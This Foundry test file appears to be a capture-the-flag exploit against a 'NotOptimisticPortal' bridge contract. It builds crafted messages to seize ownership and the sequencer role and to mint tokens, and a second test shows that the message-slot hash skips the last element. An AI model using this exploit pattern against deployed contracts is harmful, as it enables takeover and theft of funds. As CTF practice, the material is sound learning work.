// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test, console} from "forge-std/Test.sol";
import {NotOptimisticPortal} from "../src/NotOptimisticPortal.sol";
import {Attack} from "../src/Attack.sol";
import {Constants} from "./Constants.sol";


contract AttackTest is Test {
    NotOptimisticPortal internal portal;
    Attack internal attack;
    address internal attacker = makeAddr("attacker");
    Constants internal constants;

    function setUp() public {
        constants = new Constants();
        portal = new NotOptimisticPortal(
            "CTFToken",
            "CTFT",
            constants.GENESIS_RLP_BLOCK_HEADER(),
            address(uint160(uint256(keccak256("governance"))))
        );

        vm.startPrank(attacker);
        attack = new Attack(address(portal));
        vm.stopPrank();
    }

    // This test will fail due to _verifyMessageInclusion, but we will inspect the trace
    // to confirm that the internal calls for transferOwnership and updateSequencer were made.
    function test_Attack_Takeover_TraceOnly() public {
        vm.startPrank(attacker);

        address[] memory receivers = new address[](2);
        receivers[0] = address(portal); // Target: the portal itself
        receivers[1] = address(attack); // Target: the attack contract

        bytes[] memory messageData = new bytes[](2);
        // messageData[0]: Call transferOwnership_____610165642(address(attack)) on the portal
        messageData[0] = abi.encodeWithSignature("transferOwnership_____610165642(address)", address(attack));
        // messageData[1]: Call onMessageReceived(bytes calldata _rlpBlockHeader) on the attack contract
        messageData[1] = abi.encodeWithSignature("onMessageReceived(bytes)", hex"f8ffa0ed20f024a9b5b75b1dd37fe6c96b829ed766d78103b3ab8f442f3b2ebbc557b9a01dcc4de8dec75d7aab85b567b6ccd41ad312451b948a7413f0a142fd40d49347940000000000000000000000000000000000000000a0e9789400281709038288ee73d6d8b8051ee8b93faac345df1bbd8f6d1ab6d11aa0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470a0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a4708800000000000000000184039fd3998401c9c38080845fc630bb80a00000000000000000000000000000000000000000000000000000000000000000880000000000000000f8ffa0ed20f024a9b5b75b1dd37fe6c96b829ed766d78103b3ab8f442f3b2ebbc557b9a01dcc4de8dec75d7aab85b567b6ccd41ad312451b948a7413f0a142fd40d49347940000000000000000000000000000000000000000a0e9789400281709038288ee73d6d8b8051ee8b93faac345df1bbd8f6d1ab6d11aa0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470a0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a4708800000000000000000184039fd3998401c9c38080845fc630bb80a00000000000000000000000000000000000000000000000000000000000000000880000000000000000");

        NotOptimisticPortal.ProofData memory proofs;
        proofs.stateTrieProof = hex"f86eb86cf86aa120352a47fc6863b89a6b51890ef3c1550d560886c027141d2058ba1e2d4c66d99ab846f8448080a0b538f6ce53e59d01c60a3aabcb910c4065e1f080cd72f2a812f9a8605af69f15a0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470";
        proofs.storageTrieProof = hex"e5a4e3a1205a85025c44aa66bf877c387294c6426666f066c490f5a969471247d6bc63b3ba01";
        proofs.accountStateRlp = hex"f8448080a0b538f6ce53e59d01c60a3aabcb910c4065e1f080cd72f2a812f9a8605af69f15a0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470";

        portal.executeMessage(
            0x8888888888888888888888888888888888888888, // _tokenReceiver
            1,             // _amount
            receivers,
            messageData,
            1,             // _salt
            proofs,
            1
        );

        vm.stopPrank();
        assertEq(portal.owner(), address(attack), "Attack contract should be the owner");
        assertEq(portal.sequencer(), address(attack), "Attack contract should be the sequencer");
        uint256 expectedBalance = 1;
        assertEq(portal.balanceOf(0x8888888888888888888888888888888888888888), expectedBalance, "Attacker should have minted tokens");
    }

    // Re-implementation of the internal function _computeMessageSlot
    function _computeMessageSlot(
        address _tokenReceiver,
        uint256 _amount,
        address[] memory _messageReceivers,
        bytes[] memory _messageDatas,
        uint256 _salt
    ) internal pure returns(bytes32){
        bytes32 messageReceiversAccumulatedHash;
        bytes32 messageDatasAccumulatedHash;
        if(_messageReceivers.length != 0){
            for(uint i; i < _messageReceivers.length - 1; i++){
                messageReceiversAccumulatedHash = keccak256(abi.encode(messageReceiversAccumulatedHash, _messageReceivers[i]));
                messageDatasAccumulatedHash = keccak256(abi.encode(messageDatasAccumulatedHash, _messageDatas[i]));
            }
        }
        return keccak256(abi.encode(
            _tokenReceiver,
            _amount,
            messageReceiversAccumulatedHash,
            messageDatasAccumulatedHash,
            _salt
        ));
    }

    function test_ComputeMessageSlotLastElementBug() public {
        address _tokenReceiver = 0x8888888888888888888888888888888888888888;
        uint256 _amount = 1;
        uint256 _salt = 1;

        // --- Base parameters from test_Attack_Takeover_TraceOnly ---
        address[] memory baseReceivers = new address[](2);
        baseReceivers[0] = address(portal);
        baseReceivers[1] = address(attack);

        bytes[] memory baseMessageData = new bytes[](2);
        baseMessageData[0] = abi.encodeWithSignature("transferOwnership_____610165642(address)", address(attack));
        baseMessageData[1] = abi.encodeWithSignature("onMessageReceived(bytes)", hex"");

        // Calculate hash1 with base parameters
        bytes32 hash1 = _computeMessageSlot(
            _tokenReceiver,
            _amount,
            baseReceivers,
            baseMessageData,
            _salt
        );
        console.log("Hash 1 (base parameters):");
        console.logBytes32(hash1);

        // --- Modified parameters: ONLY the last element is changed ---
        address[] memory modifiedReceivers = new address[](2);
        modifiedReceivers[0] = baseReceivers[0]; // Same as base
        modifiedReceivers[1] = makeAddr("new_attack_address"); // Modified last element

        bytes[] memory modifiedMessageData = new bytes[](2);
        modifiedMessageData[0] = baseMessageData[0]; // Same as base
        modifiedMessageData[1] = abi.encodeWithSignature("onMessageReceived(bytes)", hex"deadbeef"); // Modified last element

        // Calculate hash2 with modified parameters
        bytes32 hash2 = _computeMessageSlot(
            _tokenReceiver,
            _amount,
            modifiedReceivers,
            modifiedMessageData,
            _salt
        );
        console.log("Hash 2 (last element modified):");
        console.logBytes32(hash2);

        // If the bug exists, hash1 and hash2 should be equal.
        assertEq(hash1, hash2, "_computeMessageSlot bug: Last element is being skipped!");
        console.log("Bug verified: _computeMessageSlot skips the last element with these parameters.");
    }
}
